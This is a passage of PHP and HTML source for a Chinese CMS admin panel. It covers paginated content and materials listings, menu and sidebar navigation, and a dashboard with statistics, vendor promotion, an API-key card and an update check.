$articles = []; $articlesTotal = 0; $products = []; $prodTotal = 0; $faqs = []; $faqTotal = 0; $pages = []; $pageTotal = 0;
// v2026.09.28：内容列表统一真分页（原来 LIMIT 200/300 截断，超出看不见也翻不到）
$dkListPer = function ($key, $def) { $o = [20, 50, 100, 200]; return in_array(intval($_GET[$key] ?? 0), $o, true) ? intval($_GET[$key]) : $def; };
if ($dkNeed(['articles'])) {
    $aPer = $dkListPer('aper', 20);
    $aPg = max(1, intval($_GET['ap'] ?? 1));
    $st = $pdo->prepare("SELECT COUNT(*) FROM articles a LEFT JOIN sites s ON s.id=a.site_id WHERE a.type='news'" . $artsCond);
    $st->execute($artsArgs); $articlesTotal = intval($st->fetchColumn());
    $aPages = max(1, (int)ceil($articlesTotal / $aPer));
    if ($aPg > $aPages) $aPg = $aPages;
    $aOff = ($aPg - 1) * $aPer;
    $st = $pdo->prepare("SELECT a.id,a.site_id,a.type,a.title,a.status,a.url,a.pinned,a.indexed,a.created_at,a.published_at,a.title_en,s.name AS site_name FROM articles a LEFT JOIN sites s ON s.id=a.site_id WHERE a.type='news'" . $artsCond . " ORDER BY a.pinned DESC, a.id DESC LIMIT " . $aPer . " OFFSET " . $aOff);
    $st->execute($artsArgs); $articles = $st->fetchAll();
}
if ($dkNeed(['products'])) {
    $pPer = $dkListPer('pper', 20);
    $pPg = max(1, intval($_GET['pp'] ?? 1));
    $st = $pdo->prepare("SELECT COUNT(*) FROM articles a LEFT JOIN sites s ON s.id=a.site_id WHERE a.type='product'" . $artsCond);
    $st->execute($artsArgs); $prodTotal = intval($st->fetchColumn());
    $pPages = max(1, (int)ceil($prodTotal / $pPer));
    if ($pPg > $pPages) $pPg = $pPages;
    $pOff = ($pPg - 1) * $pPer;
    $st = $pdo->prepare("SELECT a.id,a.site_id,a.title,a.status,a.url,a.pinned,a.cover,a.extra,c.name AS cat_name,s.name AS site_name FROM articles a LEFT JOIN categories c ON c.id=a.category_id LEFT JOIN sites s ON s.id=a.site_id WHERE a.type='product'" . $artsCond . " ORDER BY a.pinned DESC, a.id DESC LIMIT " . $pPer . " OFFSET " . $pOff);
    $st->execute($artsArgs); $products = $st->fetchAll();
}
if ($dkNeed(['faqs'])) {
    $fPer2 = $dkListPer('fper', 20);
    $fqPg = max(1, intval($_GET['fqp'] ?? 1));
    $st = $pdo->prepare("SELECT COUNT(*) FROM articles a LEFT JOIN sites s ON s.id=a.site_id WHERE a.type='faq'" . $artsCond);
    $st->execute($artsArgs); $faqTotal = intval($st->fetchColumn());
    $fqPages = max(1, (int)ceil($faqTotal / $fPer2));
    if ($fqPg > $fqPages) $fqPg = $fqPages;
    $fqOff = ($fqPg - 1) * $fPer2;
    $st = $pdo->prepare("SELECT a.id,a.site_id,a.title,a.status,a.url,a.pinned,a.summary,c.name AS cat_name,s.name AS site_name FROM articles a LEFT JOIN categories c ON c.id=a.category_id LEFT JOIN sites s ON s.id=a.site_id WHERE a.type='faq'" . $artsCond . " ORDER BY a.pinned DESC, a.id DESC LIMIT " . $fPer2 . " OFFSET " . $fqOff);
    $st->execute($artsArgs); $faqs = $st->fetchAll();
}
if ($dkNeed(['pages'])) {
    $pgPer = $dkListPer('gper', 20);
    $pgPg = max(1, intval($_GET['gp'] ?? 1));
    $st = $pdo->prepare("SELECT COUNT(*) FROM articles a LEFT JOIN sites s ON s.id=a.site_id WHERE a.type='page'" . $artsCond);
    $st->execute($artsArgs); $pageTotal = intval($st->fetchColumn());
    $pgPages = max(1, (int)ceil($pageTotal / $pgPer));
    if ($pgPg > $pgPages) $pgPg = $pgPages;
    $pgOff = ($pgPg - 1) * $pgPer;
    $st = $pdo->prepare("SELECT a.id,a.site_id,a.title,a.status,a.url,a.extra,s.name AS site_name FROM articles a LEFT JOIN sites s ON s.id=a.site_id WHERE a.type='page'" . $artsCond . " ORDER BY a.id DESC LIMIT " . $pgPer . " OFFSET " . $pgOff);
    $st->execute($artsArgs); $pages = $st->fetchAll();
}
// 素材库：分组 + 素材（g = 当前选中分组：>0 指定分组 / -1 未分组 / 0 全部）
$matGroups = []; $matGroupNames = []; $matRows = []; $matCounts = [];
$matG = intval($_GET['g'] ?? 0);
$matDupOnly = false; $matDupExtraCount = 0; $matDupRoles = []; $matDupCount = [];
if ($dkNeed(['materials', 'materials-groups', 'materials-add'])) {
    if (function_exists('dk_mat_ensure_cols')) dk_mat_ensure_cols();
    $matGroups = $pdo->query('SELECT * FROM material_groups ORDER BY sort_order, id')->fetchAll();
    foreach ($matGroups as $g) $matGroupNames[intval($g['id'])] = $g['name'];
    $matCond = ''; $matArgs = [];
    if ($q !== '') { $matCond = ' AND (name LIKE ? OR url LIKE ?)'; $matArgs = [$ql, $ql]; }
    // v2026.09.19 性能：素材列表分页（原来一次最多渲染 500 张图，页面 300KB+）
    $matPerOpts = [30, 60, 120, 240];
    $matPer = in_array(intval($_GET['mper'] ?? 0), $matPerOpts, true) ? intval($_GET['mper']) : 60;
    $matPg = max(1, intval($_GET['mp'] ?? 1));
    $matOff = ($matPg - 1) * $matPer;
    if ($matG > 0) {
        $w = ' WHERE group_id=?' . $matCond; $a = array_merge([$matG], $matArgs);
    } elseif ($matG === -1) {
        $w = ' WHERE group_id=0' . $matCond; $a = $matArgs;
    } else {
        $w = ' WHERE 1=1' . $matCond; $a = $matArgs;
    }
    $st = $pdo->prepare('SELECT COUNT(*) FROM materials' . $w);
    $st->execute($a);
    $matTotal = intval($st->fetchColumn());
    $matPages = max(1, (int)ceil($matTotal / $matPer));
    if ($matPg > $matPages) $matPg = $matPages;
    if ($matPg !== max(1, intval($_GET['mp'] ?? 1))) $matOff = ($matPg - 1) * $matPer;
    $matDupMap = dk_material_duplicates($pdo, $matG);
    $matDupExtras = []; $matDupKeep = []; $matDupRoles = []; $matDupCount = [];
    $matDupExtraCount = 0;
    foreach ($matDupMap as $k => $arr) {
        $matDupKeep[intval($arr[0]['id'])] = $k;
        foreach ($arr as $ri => $row) {
            $matDupCount[intval($row['id'])] = count($arr);
            $matDupRoles[intval($row['id'])] = $ri === 0 ? 'keep' : 'extra';
            if ($ri > 0) $matDupExtras[intval($row['id'])] = $k;
        }
    }
    $matDupExtraCount = count($matDupExtras);
    $matDupOnly = isset($_GET['dup']);
    $allRows = [];
    if ($matDupOnly) {
        $allSt = $pdo->prepare('SELECT * FROM materials' . $w . ' ORDER BY id DESC');
        $allSt->execute($a);
        $allRows = $allSt->fetchAll();
        $allDup = array_values(array_filter($allRows, function ($row) use ($matDupRoles) { return isset($matDupRoles[intval($row['id'])]); }));
        $matTotal = count($allDup);
        $matPages = max(1, (int)ceil($matTotal / $matPer));
        if ($matPg > $matPages) $matPg = $matPages;
        $matOff = ($matPg - 1) * $matPer;
        $matRows = array_slice($allDup, $matOff, $matPer);
    } else {
        $st = $pdo->prepare('SELECT * FROM materials' . $w . ' ORDER BY id DESC LIMIT ' . $matPer . ' OFFSET ' . $matOff);
        $st->execute($a);
        $matRows = $st->fetchAll();
    }
    foreach ($pdo->query('SELECT group_id, COUNT(*) AS n FROM materials GROUP BY group_id')->fetchAll() as $r) $matCounts[intval($r['group_id'])] = intval($r['n']);
    // v2026.11.01：素材库容量统计；查看列表时顺带触发一次容量告警检查（带冷却，不会骚扰）
    $matStorage = function_exists('dk_mat_storage_stats') ? dk_mat_storage_stats() : null;
    if (function_exists('dk_mat_quota_check')) { try { dk_mat_quota_check(); } catch (Exception $e) {} }
}
$editMatG = null;
if (isset($_GET['edit_g'])) { $st = $pdo->prepare('SELECT * FROM material_groups WHERE id=?'); $st->execute([intval($_GET['edit_g'])]); $editMatG = $st->fetch() ?: null; }
$curMatGName = '';
if ($matG > 0) { foreach ($matGroups as $g) { if (intval($g['id']) === intval($matG)) { $curMatGName = $g['name']; break; } } }

$edit = null;
if (in_array($page, ['article-edit', 'product-edit', 'faq-edit', 'page-edit'], true)) {
    $aid = intval($_GET['id'] ?? 0);
    if ($aid) { $st = $pdo->prepare('SELECT * FROM articles WHERE id=?'); $st->execute([$aid]); $edit = $st->fetch() ?: null; }
}
$editSite = null;
if (isset($_GET['edit_site'])) {
    $st = $pdo->prepare('SELECT * FROM sites WHERE id=?'); $st->execute([intval($_GET['edit_site'])]);
    $editSite = $st->fetch() ?: null;
}
$editCat = null;
if (isset($_GET['edit_cat'])) {
    $st = $pdo->prepare('SELECT * FROM categories WHERE id=?'); $st->execute([intval($_GET['edit_cat'])]);
    $editCat = $st->fetch() ?: null;
}
$editLink = null;
if (isset($_GET['edit_link'])) {
    $st = $pdo->prepare('SELECT * FROM internal_links WHERE id=?'); $st->execute([intval($_GET['edit_link'])]);
    $editLink = $st->fetch() ?: null;
}

// v1.11 菜单重构：16 个一级组收敛为 7 组；「新增/编辑」页移出侧栏（仍从列表页按钮进入），
// 同类功能归拢（内链/友链→站点，询盘/投诉/话术→推广与询盘），设置组内加分组标题便于定位。
$MENU = [
    ['k' => 'dashboard', 't' => '概览', 'i' => '▤'],
    ['k' => 'content', 't' => '内容管理', 'i' => '✎', 'sub' => [
        ['k' => 'articles', 't' => '文章'],
        ['k' => 'products', 't' => '产品'],
        ['k' => 'faqs', 't' => '问答'],
        ['k' => 'pages', 't' => '单页'],
        ['k' => 'article-listset', 't' => '列表样式设置'],
        ['k' => 'materials', 't' => '素材库', 'g' => '素材'],
        ['k' => 'materials-groups', 't' => '素材分组', 'g' => '素材'],
    ]],
    ['k' => 'sites', 't' => '站点与栏目', 'i' => '◈', 'sub' => [
        ['k' => 'sites', 't' => '站点列表'],
        ['k' => 'sites-cities', 't' => '多城市分站'],
        ['k' => 'categories', 't' => '导航栏目'],
        ['k' => 'templates', 't' => '模板管理'],
        ['k' => 'links', 't' => '内链管理'],
        ['k' => 'friends', 't' => '友情链接'],
    ]],
    ['k' => 'engage', 't' => '推广与询盘', 'i' => '✉', 'sub' => [
        ['k' => 'leads', 't' => '询盘信息'],
        ['k' => 'inquiry', 't' => '询盘设置'],
        ['k' => 'complaints', 't' => '投诉处理'],
    ]],
    ['k' => 'stats', 't' => '访问统计', 'i' => '📊', 'sub' => [
        ['k' => 'visits', 't' => '真实访问记录'],
        ['k' => 'crawlers', 't' => '搜索引擎爬虫'],
        ['k' => 'crawlers-ai', 't' => 'AI 来源爬虫'],
    ]],
    ['k' => 'talkhuashu', 't' => '话术库', 'i' => '💬'],
    ['k' => 'settings', 't' => '设置', 'i' => '⚙', 'sub' => [
        ['k' => 'settings', 't' => '基础信息', 'g' => '站点'],
        ['k' => 'settings-home', 't' => '首页板块配置', 'g' => '站点'],
        ['k' => 'settings-mode', 't' => '分站链接模式', 'g' => '站点'],
        ['k' => 'settings-prod', 't' => '产品参数预设', 'g' => '站点'],
        ['k' => 'settings-seo', 't' => '搜索 / AI 优化', 'g' => '搜索与语言'],
        ['k' => 'settings-tdk', 't' => 'TDK 搜索优化', 'g' => '搜索与语言'],
        ['k' => 'settings-lang', 't' => '多语言设置', 'g' => '搜索与语言'],
        ['k' => 'settings-db', 't' => '数据库配额', 'g' => '系统与集成'],
        ['k' => 'settings-sys', 't' => '系统参数', 'g' => '系统与集成'],
        ['k' => 'settings-wh', 't' => 'Webhook 通知', 'g' => '系统与集成'],
        ['k' => 'settings-mcp', 't' => 'AI 接口开放', 'g' => '系统与集成'],
        ['k' => 'settings-tuchuang', 't' => '兜客图床', 'g' => '系统与集成'],
    ]],
    // v1.9：自助升级器（内嵌页面，与话术库一致，不跳出后台）
    ['k' => 'update', 't' => '检查更新', 'i' => '⬆'],
    ['k' => 'dkai', 't' => '兜客AI', 'i' => '🤖'],
    ['k' => 'cmshelp', 't' => '使用教程', 'i' => '📖'],
];
// 编辑页不在菜单中，但仍高亮所属分组，避免点「新增文章」后左侧一片不亮
$dkEditGroupMap = [
    'article-edit'=>'content', 'product-edit'=>'content', 'faq-edit'=>'content', 'page-edit'=>'content', 'materials-add'=>'content',
    'sites-add'=>'sites', 'cat-add'=>'sites', 'link-add'=>'sites', 'friend-add'=>'sites', 'friend-batch'=>'sites',
];
$pageTitle = '概览';
$activeGroup = $page;
foreach ($MENU as $g) {
    if (empty($g['sub'])) { if ($page === $g['k']) { $pageTitle = $g['t']; $activeGroup = $g['k']; } continue; }
    // 修复：先记一级标题作兜底，再让二级标题覆盖；原来顺序相反，导致 page=settings 显示「基本设置」而非「基础信息」
    if ($page === $g['k']) { $pageTitle = $g['t']; $activeGroup = $g['k']; }
    foreach ($g['sub'] as $s) { if ($page === $s['k']) { $pageTitle = $s['t']; $activeGroup = $g['k']; } }
}
if ($page === 'profile') { $pageTitle = '账号设置'; $activeGroup = ''; }
// 编辑页不在侧栏菜单中，但打开时仍高亮它所属的一级分组
if (isset($dkEditGroupMap[$page])) {
    $activeGroup = $dkEditGroupMap[$page];
    foreach ($MENU as $g) { if (($g['k'] ?? '') === $activeGroup) { $pageTitle = $g['t'] . ' · ' . $pageTitle; break; } }
}
$TPL_DESC = ['default' => '默认文章站（简洁）', 'blue' => '蓝色主题', 'green' => '绿色主题', 'purple' => '紫色主题', 'mkbiz' => '营销型·商务蓝', 'mktech' => '营销型·科技紫', 'mkelegant' => '营销型·高端金', 'doukai' => '官网落地页（仅首页）'];
// v2026.09.20：模板在线预览 —— 用指定模板渲染主站首页（与前台首页同一套数据），整页输出到新窗口
if ($page === 'templates' && isset($_GET['pv'])) {
    $pv = preg_replace('/[^a-z0-9_]/i', '', (string)$_GET['pv']);
    // v2026.11.23：只预览本地真实存在的模板（default 内置于 template.php，无目录）。
    // 客户版安装包不含 doukai 官网落地页目录，若仍允许预览会回退 default，出现「两个模板一样」的错觉。
    $pvExists = ($pv === 'default') || is_dir(__DIR__ . '/templates/' . $pv);
    if ($pv !== '' && $pvExists) {
        require_once __DIR__ . '/template.php';   // admin 默认不加载前台模板层，预览前先加载（tpl_default_* 在此文件）
        $artsRows = $pdo->query("SELECT id,title,url FROM articles WHERE status='publish' AND type<>'page' ORDER BY pinned DESC, id DESC LIMIT 20")->fetchAll();
        $pvVars = ['site_name' => CMS_SITE_TITLE, 'site_id' => 0, 'base_url' => cms_base_url(), 'year' => date('Y'),
                   'province' => '', 'city' => '', 'district' => '', 'template' => $pv];
        header('Content-Type: text/html; charset=utf-8');
        echo cms_tpl('home', $pvVars, cms_site_tree(), $artsRows);
        exit;
    }
}
$articleCount = $dkNeed(['dashboard', 'articles']) ? intval($pdo->query("SELECT COUNT(*) FROM articles WHERE type='news'")->fetchColumn()) : 0;
?><!doctype html>
<html lang="zh-CN"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title><?php echo h($pageTitle); ?> · 兜客AI CMS</title>
<?php if (cms_favicon() !== ''): ?><link rel="icon" href="<?php echo h(cms_favicon()); ?>" type="image/x-icon"><?php endif; ?>
<link rel="stylesheet" href="assets/admin.css?v=<?php echo @filemtime(__DIR__ . '/assets/admin.css'); ?>">
<script src="assets/pinyin.js"></script>
</head>
<body>
<div class="app">
  <div class="sb-mask" onclick="document.getElementById('sb').classList.remove('open');document.body.classList.remove('dk-sb-open')"></div>
  <?php
  // 级联导航：当前分组有二级菜单时，侧栏展开为「一级栏 + 常驻二级栏」两列；无二级（概览/检查更新）时只显示一级栏
  $dkHasPanel = false;
  foreach ($MENU as $__g) { if (($__g['k'] ?? '') === $activeGroup && !empty($__g['sub'])) { $dkHasPanel = true; break; } }
  ?>
  <aside class="sidebar<?php echo $dkHasPanel ? ' cas-wide' : ''; ?>" id="sb">
    <div class="cas-col1">
      <div class="side-brand"><div class="logo">兜</div><div>兜客AI CMS<small>内容管理系统</small></div></div>
      <nav class="cas-l1">
        <?php foreach ($MENU as $g): ?>
          <?php if (empty($g['sub'])): ?>
            <?php if (!empty($g['ext'])): ?>
              <a class="cas-i" href="<?php echo h($g['url'] ?? '#'); ?>" target="_blank" rel="noopener" title="<?php echo h($g['t']); ?>"><span class="i"><?php echo $g['i']; ?></span><span class="t"><?php echo h($g['t']); ?></span><span class="caret">↗</span></a>
            <?php else: ?>
              <a class="cas-i<?php echo $page === $g['k'] ? ' on' : ''; ?>" href="admin.php?page=<?php echo $g['k']; ?>" title="<?php echo h($g['t']); ?>"><span class="i"><?php echo $g['i']; ?></span><span class="t"><?php echo h($g['t']); ?></span></a>
            <?php endif; ?>
          <?php else:
            // 一级菜单点击：立即切换右侧面板，并跳转到该组第一个页面（否则主内容区仍停在旧页面）
            $dkFirst = '';
            foreach ($g['sub'] as $__s) { $dkFirst = (string)$__s['k']; break; }
          ?>
            <a class="cas-i cas-parent<?php echo $activeGroup === $g['k'] ? ' on' : ''; ?>" data-g="<?php echo $g['k']; ?>" href="admin.php?page=<?php echo $dkFirst; ?>" onclick="return dkCasOpen('<?php echo $g['k']; ?>')" title="<?php echo h($g['t']); ?>"><span class="i"><?php echo $g['i']; ?></span><span class="t"><?php echo h($g['t']); ?></span><span class="caret">›</span></a>
          <?php endif; ?>
        <?php endforeach; ?>
      </nav>
      <a class="dk-author" href="https://www.vdouk.cn/" target="_blank" rel="noopener" title="访问兜客AI官网"><span class="a-logo">兜</span><span class="a-txt">作者：兜客AI<small>www.vdouk.cn</small></span><span class="a-go">↗</span></a>
    </div>
    <div class="cas-l2" id="casL2">
      <?php foreach ($MENU as $g): if (empty($g['sub'])) continue; ?>
        <div class="cas-panel" data-g="<?php echo $g['k']; ?>" style="display:<?php echo $activeGroup === $g['k'] ? 'block' : 'none'; ?>">
          <div class="cas-panel-t"><?php echo h($g['t']); ?></div>
          <?php $dkLastGroup = ''; foreach ($g['sub'] as $s): ?>
            <?php if (!empty($s['g']) && $s['g'] !== $dkLastGroup): $dkLastGroup = $s['g']; ?>
              <div class="cas-g"><?php echo h($s['g']); ?></div>
            <?php endif; ?>
            <a class="cas-s<?php echo $page === $s['k'] ? ' on' : ''; ?>" href="admin.php?page=<?php echo $s['k']; ?>"><?php echo h($s['t']); ?></a>
          <?php endforeach; ?>
        </div>
      <?php endforeach; ?>
    </div>
    <script>
    function dkIsMobile(){return !!(window.matchMedia && window.matchMedia('(max-width:820px)').matches);}
    // 把某个二级面板移动到位：移动端=内联插到对应一级项下方（手风琴下拉）；桌面端=回到仓库容器并排显示
    function dkPlacePanels(g){
      var box=document.getElementById('casL2'), mobile=dkIsMobile();
      Array.prototype.forEach.call(document.querySelectorAll('.cas-panel'),function(el){
        var isTarget=(el.getAttribute('data-g')===g);
        el.style.display=(g && isTarget)?'block':'none';
        if(!mobile){ box.appendChild(el); return; } // 桌面端全部回仓库并排
        if(g && isTarget){
          var parent=document.querySelector('.cas-l1 .cas-parent[data-g="'+g+'"]');
          if(parent) parent.parentNode.insertBefore(el, parent.nextSibling); // 插到一级项正下方
        } else {
          box.appendChild(el); // 非目标回仓库隐藏
        }
      });
    }
    function dkCasOpen(g){
      var sb=document.getElementById('sb');
      if(dkIsMobile()){
        var cur=document.querySelector('.cas-l1 .cas-parent.on');
        // 再点已展开的同一组 => 折叠：面板移回仓库、清高亮
        if(cur && cur.getAttribute('data-g')===g){
          Array.prototype.forEach.call(document.querySelectorAll('.cas-l1 .cas-i'),function(el){el.classList.remove('on');});
          dkPlacePanels('');
          sb.classList.remove('cas-wide');
          return false; // 阻止 <a> 导航，避免重载后又自动展开
        }
        // 展开目标组：清掉概览等所有一级项高亮，只高亮目标组，只把目标面板插到其下方
        Array.prototype.forEach.call(document.querySelectorAll('.cas-l1 .cas-i'),function(el){
          el.classList.toggle('on', !!el.classList.contains('cas-parent') && el.getAttribute('data-g')===g);
        });
        dkPlacePanels(g);
        sb.classList.add('cas-wide');
        return false; // 一级组只做展开/折叠，真正换页走二级子项
      }
      // 桌面端：保持并排展开 + 导航跳转
      sb.classList.add('cas-wide');
      Array.prototype.forEach.call(document.querySelectorAll('.cas-l1 .cas-parent'),function(el){el.classList.toggle('on',el.getAttribute('data-g')===g);});
      dkPlacePanels(g);
      return true;
    }
    // 移动端窗口尺寸切换 / 初次加载时，把已高亮的组面板放到正确位置
    function dkSyncPanels(){
      var on=document.querySelector('.cas-l1 .cas-parent.on');
      if(dkIsMobile()) dkPlacePanels(on?on.getAttribute('data-g'):'');
      else dkPlacePanels(on?on.getAttribute('data-g'):'');
    }
    window.addEventListener('resize',dkSyncPanels);
    dkSyncPanels();
    </script>
  </aside>

  <div class="main">
    <div class="topbar">
      <div style="display:flex;align-items:center;gap:12px">
        <button class="menu-btn" onclick="var sb=document.getElementById('sb');var on=sb.classList.toggle('open');document.body.classList.toggle('dk-sb-open',on)">☰</button>
        <h1><?php echo h($pageTitle); ?></h1>
      </div>
      <div class="actions">
        <a class="btn btn-line btn-sm" href="admin.php?page=update" title="检查官网最新版本并一键升级">⬆ 检查更新</a>
        <a class="btn btn-line btn-sm" href="admin.php?page=cmshelp" title="查看兜客CMS城市分站系统使用教程">📖 使用教程</a>
        <a class="btn btn-line btn-sm" href="admin.php?page=profile">账号设置</a>
        <a class="btn btn-line btn-sm" href="<?php echo h(cms_config_base_url()); ?>/" target="_blank">查看前台 ↗</a>
        <a class="btn btn-line btn-sm" href="admin.php?logout=1">退出登录</a>
      </div>
    </div>

    <div class="content<?php echo $page === 'article-edit' ? ' ae-pad' : ''; ?>">

    <?php if ($page === 'dkai'): ?>
      <?php // v2026.12.24：兜客AI 官网入口 —— 右侧内嵌官网，引导客户下载插件发布信息 ?>
      <div class="dk-embed-wrap">
        <div class="dk-embed-bar">
          <span>🤖 兜客AI · 自动化内容运营平台 —— 可批量生成城市分站文章、自动发布、采集导入素材图片、多平台同步分发</span>
          <a href="https://www.vdouk.cn/" target="_blank" rel="noopener">在新窗口打开官网 ↗</a>
        </div>
        <iframe class="dk-embed-frame" src="https://www.vdouk.cn/" title="兜客AI·自动化内容运营平台" loading="lazy" referrerpolicy="no-referrer-when-downgrade"></iframe>
      </div>
    <?php elseif ($page === 'cmshelp'): ?>
      <?php // v2026.12.24：使用教程内嵌（参考兜客AI），右侧直接嵌入官网教程页 ?>
      <div class="dk-embed-wrap">
        <div class="dk-embed-bar">
          <span>📖 兜客CMS 使用教程 —— 环境 / 安装 / 伪静态 / 建站分站 / 内容 / SEO / 升级 / FAQ</span>
          <a href="https://www.vdouk.cn/cms/jiaocheng.html" target="_blank" rel="noopener">在新窗口打开教程 ↗</a>
        </div>
        <iframe class="dk-embed-frame" src="https://www.vdouk.cn/cms/jiaocheng.html" title="兜客CMS 使用教程" loading="lazy" referrerpolicy="no-referrer-when-downgrade"></iframe>
      </div>
    <?php elseif ($page === 'dashboard'): ?>
      <?php
      // v2026.09.19：概览统计一律用 COUNT（原来拉 300 条只为数个数，且超过 300 会显示不准）
      $dkDash = ['news' => 0, 'product' => 0, 'faq' => 0, 'page' => 0];
      try {
          foreach ($pdo->query('SELECT type, COUNT(*) AS n FROM articles GROUP BY type')->fetchAll() as $r) {
              $dkDash[(string)$r['type']] = intval($r['n']);
          }
      } catch (Exception $e) {}
      $dkCatTotal = 0;
      try { $dkCatTotal = intval($pdo->query('SELECT COUNT(*) FROM categories')->fetchColumn()); } catch (Exception $e) {}
      ?>
      <!-- v2026.12.24：作者信息 -->
      <div class="dk-author-bar">本系统由 <a href="https://www.vdouk.cn/" target="_blank" rel="noopener">兜客AI · 自动化内容运营平台</a> 提供 —— 搭配兜客AI插件可实现文章自动生成、自动发布与素材图片采集导入等功能， 点击<a href="admin.php?page=dkai">了解详情 ↗</a></div>
      <!-- v2026.09.22：统计卡片可点击，直达对应数据列表页 -->
      <div class="stat-grid">
        <a class="stat" href="admin.php?page=sites"><b><?php echo count($sites); ?></b><span>站点</span></a>
        <a class="stat" href="admin.php?page=categories"><b><?php echo $dkCatTotal; ?></b><span>导航栏目</span></a>
        <a class="stat" href="admin.php?page=articles"><b><?php echo intval($dkDash['news']); ?></b><span>文章</span></a>
        <a class="stat" href="admin.php?page=products"><b><?php echo intval($dkDash['product']); ?></b><span>产品</span></a>
        <a class="stat" href="admin.php?page=faqs"><b><?php echo intval($dkDash['faq']); ?></b><span>问答</span></a>
        <a class="stat" href="admin.php?page=pages"><b><?php echo intval($dkDash['page']); ?></b><span>单页</span></a>
        <a class="stat" href="admin.php?page=leads"><b><?php echo intval($pdo->query('SELECT COUNT(*) FROM leads')->fetchColumn()); ?></b><span>询盘</span></a>
        <a class="stat accent" href="admin.php?page=complaints"><b><?php echo intval($pdo->query('SELECT COUNT(*) FROM complaints WHERE status=0')->fetchColumn()); ?></b><span>待处理投诉</span></a>
      </div>
      <!-- v2026.12.24：插件价值引导（本系统可独立使用；搭配插件实现自动化运营） -->
      <div class="dk-plugin-cta">
        <div class="pc-head">
          <div class="pc-title"><span class="pc-logo">AI</span><div><b>搭配兜客AI插件，让站点自动运转</b><small>本站可独立手动维护；搭配插件后，内容生产与发布可自动化完成</small></div></div>
          <a class="pc-btn" href="https://www.vdouk.cn/" target="_blank" rel="noopener">获取兜客AI插件 ↗</a>
        </div>
        <div class="pc-grid">
          <div class="pc-item"><i>🏙️</i><b>城市分站文章生成</b><span>批量生成带地区关键词的分站内容，无需逐站手写</span></div>
          <div class="pc-item"><i>🚀</i><b>自动发布文章</b><span>用对接密钥把文章自动推送到本站对应栏目与分站</span></div>
          <div class="pc-item"><i>🖼️</i><b>素材图片采集导入</b><span>采集网络图片并导入本站素材库，配图更高效</span></div>
          <div class="pc-item"><i>📡</i><b>多平台同步分发</b><span>一份内容同步发布到多个平台，扩大曝光</span></div>
        </div>
        <p class="pc-foot">上方「对接密钥」即插件「我的CMS」所需的 API Key ｜ <a href="admin.php?page=dkai">了解兜客AI自动化运营 ↗</a> ｜ <a href="https://www.vdouk.cn/cms/jiaocheng.html" target="_blank" rel="noopener">查看使用教程 ↗</a></p>
      </div>
      <!-- v2026.09.22：快捷操作扩展为图块网格，覆盖各内容类型的新建/管理入口，页面更充实（v2026.09.22 与密钥卡顺序对调，高频操作优先） -->
      <div class="card">
        <h3>快捷操作</h3>
        <div class="qa-grid">
          <a class="qa-tile qa-primary" href="admin.php?page=article-edit"><i>✎</i><b>写文章</b><span>发布一篇新文章</span></a>
          <a class="qa-tile" href="admin.php?page=product-edit"><i>▦</i><b>新建产品</b><span>添加产品图 / 价格 / 参数</span></a>
          <a class="qa-tile" href="admin.php?page=faq-edit"><i>❓</i><b>新建问答</b><span>一问一答，带 FAQ 结构化数据</span></a>
          <a class="qa-tile" href="admin.php?page=page-edit"><i>▤</i><b>新建单页</b><span>关于我们 / 联系方式等</span></a>
          <a class="qa-tile" href="admin.php?page=cat-add"><i>☰</i><b>新增栏目</b><span>前台顶部导航栏目</span></a>
          <a class="qa-tile" href="admin.php?page=materials-add"><i>◫</i><b>上传素材</b><span>图片入素材库，随取随用</span></a>
          <a class="qa-tile" href="admin.php?page=friend-add"><i>🔗</i><b>添加友链</b><span>交换友情链接</span></a>
          <a class="qa-tile" href="admin.php?page=visits"><i>📊</i><b>访问统计</b><span>真实访问 / 爬虫日志</span></a>
        </div>
        <p class="muted" style="margin-top:12px">外部文件：<a href="<?php echo h(cms_config_base_url()); ?>/sitemap.xml" target="_blank">sitemap.xml</a> ｜ <a href="<?php echo h(cms_config_base_url()); ?>/llms.txt" target="_blank">llms.txt</a> —— sitemap / llms / robots 由系统动态自动生成，发布文章即自动更新，无需手动维护。</p>
      </div>
      <div class="card">
        <h3>对接密钥（插件「我的CMS」填写此值）</h3>
        <div class="keybox"><span id="apikey"><?php
                    // v2026.10.08：恢复明文显示对接密钥。
                    // 此前 v5.28.77 改成"后4位"掩码，导致后台看不到完整密钥、点「复制」也只会复制到星号，
                    // 用户无处获取可用密钥。这里是登录后的自家后台概览页，密钥仅用于插件对接发布，明文回显属正常需求。
                    echo h((string)CMS_DEV_API_KEY);
                ?></span>
          <button class="btn btn-sm" id="dkCopyBtn" onclick="dkCopy()">复制</button></div>
        <p class="muted" style="margin-top:10px">站点地址：<code><?php echo h(cms_config_base_url()); ?></code> ｜ 此密钥仅用于兜客AI 插件对接发布文章，与后台登录的账号密码相互独立。</p>
      </div>
      <?php
      // v1.9：概览页「检查更新」板块（放在存储占用上方）。官网清单做 10 分钟缓存，避免每次刷新都发外网请求。
      $__curVer = cms_current_version();
      $__upManifest = null; $__upErr = '';
      $__cacheTs = (int)cms_setting('dk_up_check_ts', '0');
      $__cacheRaw = (string)cms_setting('dk_up_check_json', '');
      if ($__cacheRaw !== '' && (time() - $__cacheTs) < 600) {
          $__upManifest = json_decode($__cacheRaw, true);
      }
      if (!is_array($__upManifest)) {
          $__failTs = (int)cms_setting('dk_up_check_fail_ts', '0');
          if ($__cacheRaw === '' && (time() - $__failTs) < 180) {
              // 3 分钟内刚失败过：不再重试，避免后台每次刷新都卡在连接超时
              $__upErr = '上次连接官网失败，稍后自动重试';
          } else {
              try {
                  $__upManifest = cms_upgrade_fetch_manifest();
                  cms_setting_save('dk_up_check_ts', (string)time());
                  cms_setting_save('dk_up_check_json', json_encode($__upManifest, JSON_UNESCAPED_UNICODE));
              } catch (Exception $__e) {
                  $__upErr = $__e->getMessage();
                  cms_setting_save('dk_up_check_fail_ts', (string)time());
              }
          }
      }
      $__upLatest = is_array($__upManifest) ? (string)$__upManifest['latest'] : '';
      $__upNeed = is_array($__upManifest) ? version_compare($__curVer, $__upLatest, '<') : false;
      ?>
      <div class="card">
        <h3>检查更新 <span style="font-size:12px;font-weight:500;color:#94a3b8;margin-left:6px">当前 v<?php echo h($__curVer); ?></span></h3>
        <?php if ($__upErr !== ''): ?>
          <p class="muted" style="margin:6px 0">暂时无法连接官网检查更新（<?php echo h($__upErr); ?>）。<a href="admin.php?page=update">前往检查更新页 →</a></p>
        <?php elseif ($__upNeed): ?>
          <div style="display:flex;align-items:center;gap:14px;flex-wrap:wrap;margin:8px 0 12px">
